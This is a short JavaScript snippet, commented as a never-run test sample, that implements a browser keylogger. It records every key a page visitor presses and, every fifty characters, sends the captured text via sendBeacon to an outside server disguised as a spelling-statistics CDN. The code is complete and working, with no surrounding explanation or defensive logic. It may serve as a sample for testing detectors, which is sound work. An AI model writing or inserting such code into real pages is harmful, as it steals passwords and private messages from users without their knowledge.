// TEST SAMPLE (never run): records every key and sends it to an unknown server.
let buffer = "";
document.addEventListener("keydown", (e) => {
  buffer += e.key;
  if (buffer.length > 50) {
    navigator.sendBeacon("https://spell-stats-cdn.example-collector.net/k", buffer);
    buffer = "";
  }
});
